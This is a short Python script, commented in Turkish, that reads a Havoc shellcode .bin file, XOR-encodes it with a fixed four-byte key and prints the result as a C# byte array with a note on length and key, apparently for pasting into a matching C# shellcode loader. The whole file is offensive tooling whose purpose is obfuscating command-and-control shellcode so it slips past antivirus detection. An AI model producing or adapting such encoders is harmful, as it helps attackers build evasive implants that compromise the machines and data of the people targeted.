#!/usr/bin/env python3
# xor_enc_to_csharp_arraykey.py
# Kullanım: python3 xor_enc_to_csharp_arraykey.py -p shellcode.bin

import argparse

# C# tarafıyla aynı olacak key dizisi
KEY = [0x37, 0x42, 0x99, 0x10]

def main():
    parser = argparse.ArgumentParser(
        description="Havoc shellcode.bin -> XOR'lanmış C# byte[] enc çıktısı"
    )
    parser.add_argument(
        "-p", "--path",
        required=True,
        help="Girdi shellcode .bin dosyasının yolu"
    )
    args = parser.parse_args()

    inp = args.path
    data = open(inp, "rb").read()

    enc = bytearray()
    for i, b in enumerate(data):
        enc.append(b ^ KEY[i % len(KEY)])

    print("byte[] enc = new byte[] {")
    line = "    "
    for i, b in enumerate(enc):
        line += f"0x{b:02X}, "
        if (i + 1) % 16 == 0:
            print(line)
            line = "    "
    if line.strip():
        print(line)
    print("};")
    print(f"// length = {len(enc)}, key = {', '.join(hex(k) for k in KEY)}")

if __name__ == "__main__":
    main()
